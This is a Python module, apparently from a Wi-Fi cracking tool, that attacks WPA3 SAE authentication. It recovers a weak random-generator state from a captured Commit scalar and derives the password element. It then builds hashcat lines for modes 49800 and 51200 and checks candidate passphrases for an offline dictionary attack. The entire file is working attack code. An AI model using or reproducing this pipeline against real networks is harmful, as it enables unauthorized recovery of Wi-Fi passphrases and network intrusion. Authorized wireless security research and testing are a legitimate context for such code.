"""A recovered SAE Commit as a dictionary target: PT for hash-to-element, PWE.x for
hunting-and-pecking."""
import time
from dataclasses import dataclass
from typing import Optional

from wifit3.crack import sae
from wifit3.crack.state_search import rand_and_mask, recover_state, scalar_of
from wifit3.dot11.mac import mac_to_str, str_to_mac
from wifit3.dot11.sae import SaeCommitStatus, SaeGroup
from wifit3.models import AccessPoint, HashMode
from wifit3.persist.sae_capture import SaeCapture, hc49800_line, hc51200_line


@dataclass(frozen=True)
class SaeTarget:
    method: SaeCommitStatus
    ssid_bytes: bytes
    mac_a: bytes
    mac_b: bytes
    pt: Optional[sae.Point] = None
    pwe_x: Optional[int] = None


def store_recovered_state(capture: SaeCapture, state: int) -> bool:
    """Fill ``capture``'s recovery fields from a swept state; False when it fails the scalar."""
    rand, mask = rand_and_mask(state)
    if scalar_of(rand, mask) != capture.scalar:
        return False
    pwe = sae.pwe_from_commit(mask, (capture.element_x, capture.element_y))
    if pwe is None:
        return False
    capture.lfsr_state, capture.mask = state, mask
    capture.pwe_x, capture.pwe_y = pwe
    return True


def recover_sae_capture(ap: AccessPoint, scalar_hex: str) -> Optional[SaeCapture]:
    """``ap``'s Commit ``scalar_hex`` with its PWE, or None when it is not P-256 or no RandomByte state
    yields its scalar. Up to ~2 s of pure Python."""
    commit = ap.sae_commits[scalar_hex]
    if commit.group != SaeGroup.P256:
        return None
    capture = SaeCapture(
        bssid=ap.bssid, ssid=ap.ssid, ssid_bytes=ap.ssid_bytes,
        client_mac=mac_to_str(commit.receiver), method=commit.method,
        group=commit.group, captured_at=int(time.time()),
        scalar=commit.scalar, element_x=commit.element_x, element_y=commit.element_y)
    state = recover_state(capture.scalar)
    if state is None or not store_recovered_state(capture, state):
        return None
    return capture


def sae_target(capture: SaeCapture) -> Optional[SaeTarget]:
    """``capture``'s dictionary target, or None until its PWE has been recovered."""
    if capture.pwe_x is None or capture.pwe_y is None or capture.ssid_bytes is None:
        return None
    mac_a, mac_b = str_to_mac(capture.bssid), str_to_mac(capture.client_mac)
    if capture.method == SaeCommitStatus.HUNT_AND_PECK:
        return SaeTarget(capture.method, capture.ssid_bytes, mac_a, mac_b, pwe_x=capture.pwe_x)
    pt = sae.pt_from_pwe((capture.pwe_x, capture.pwe_y), mac_a, mac_b)
    if pt is None:
        return None
    return SaeTarget(capture.method, capture.ssid_bytes, mac_a, mac_b, pt=pt)


def sae_hashline(capture: SaeCapture) -> Optional[str]:
    """``capture``'s line for its ``hash_mode``; None until its PWE has been recovered, for SAE-PK, and for
    H2E without an SSID, which hashcat rejects."""
    target = sae_target(capture)
    if target is None or capture.method == SaeCommitStatus.HASH_TO_ELEMENT_PUBLIC_KEY:
        return None
    if capture.hash_mode is HashMode.SAE_HNP:
        assert target.pwe_x is not None
        return hc49800_line(target.pwe_x, target.mac_a, target.mac_b, target.ssid_bytes)
    if not target.ssid_bytes:
        return None
    assert target.pt is not None
    return hc51200_line(target.pt[0], target.mac_a, target.mac_b, target.ssid_bytes, b"")


def passphrase_matches(target: SaeTarget, passphrase: bytes) -> bool:
    if target.method != SaeCommitStatus.HUNT_AND_PECK:
        return sae.derive_pt(passphrase, target.ssid_bytes) == target.pt
    if target.pwe_x is None:
        raise ValueError("hunting-and-pecking SAE target has no PWE x")
    return sae.hunting_and_pecking_matches_x(passphrase, target.mac_a, target.mac_b,
                                             target.pwe_x)
